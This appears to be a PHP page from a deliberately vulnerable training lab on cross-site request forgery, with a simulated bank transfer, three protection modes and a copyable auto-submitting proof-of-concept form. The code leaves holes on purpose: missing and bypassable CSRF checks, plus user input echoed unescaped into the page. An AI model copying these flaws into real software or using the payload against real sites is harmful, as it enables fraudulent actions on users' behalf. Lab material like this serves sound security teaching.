<?php
// DVPS - CSRF Lab
session_start();
$vuln = $_GET['vuln'] ?? 'basic';

// Simulated user account
if (!isset($_SESSION['balance'])) {
    $_SESSION['balance'] = 1000;
    $_SESSION['email'] = 'user@dvps.com';
}

$message = '';
if ($_POST && isset($_SESSION['balance'])) {
    $amount = $_POST['amount'];
    $recipient = $_POST['recipient'];

    switch($vuln) {
        case 'basic':
            // No CSRF protection
            $_SESSION['balance'] -= $amount;
            $message = "Transferred $$amount to $recipient";
            break;

        case 'referer':
            // Referer check (bypassable)
            if (strpos($_SERVER['HTTP_REFERER'] ?? '', 'dvps.com') !== false) {
                $_SESSION['balance'] -= $amount;
                $message = "Transferred $$amount to $recipient";
            } else {
                $message = "Invalid referer!";
            }
            break;

        case 'token':
            // CSRF token (proper implementation)
            if ($_POST['csrf_token'] === $_SESSION['csrf_token']) {
                $_SESSION['balance'] -= $amount;
                $message = "Transferred $$amount to $recipient";
            } else {
                $message = "Invalid CSRF token!";
            }
            break;
    }
}

// Generate CSRF token for protected version
$_SESSION['csrf_token'] = bin2hex(random_bytes(32));
?>
<!DOCTYPE html>
<html>
<head>
    <title>CSRF Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🎭 CSRF Lab</h1>
        <a href="../index.php">← Back to Access Control Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> CSRF</h3>
            <p>Current Balance: <span class="balance">$<?= $_SESSION['balance'] ?></span></p>
            <p>Try these attacks:</p>
            <ul>
                <li><strong>Basic:</strong> Create HTML form that auto-submits</li>
                <li><strong>Referer Bypass:</strong> Use data: URL or remove referer</li>
                <li><strong>Token Stealing:</strong> Extract token from page first</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=basic">No Protection</a> |
            <a href="?vuln=referer">Referer Check</a> |
            <a href="?vuln=token">CSRF Token</a>
        </div>

        <form method="POST" id="transferForm">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            <?php if ($vuln === 'token'): ?>
                <input type="hidden" name="csrf_token" value="<?= $_SESSION['csrf_token'] ?>">
            <?php endif; ?>

            Amount: <input type="number" name="amount" value="100"><br>
            Recipient: <input type="text" name="recipient" value="attacker"><br>
            <button type="submit">Transfer Money</button>
        </form>

        <?php if ($message): ?>
            <div class="message"><?= $message ?></div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>CSRF Attack Demo:</h4>
            <textarea style="width: 100%; height: 150px;" id="csrfPoc">
<!-- Save this as attack.html and open it -->
<html>
<body>
    <form action="http://your-dvps-url/csrf.php?vuln=basic" method="POST">
        <input type="hidden" name="amount" value="500">
        <input type="hidden" name="recipient" value="hacker">
    </form>
    <script>document.forms[0].submit();</script>
</body>
</html>
            </textarea>
            <button onclick="navigator.clipboard.writeText(document.getElementById('csrfPoc').value)">Copy POC</button>
        </div>
    </div>
</body>
</html>
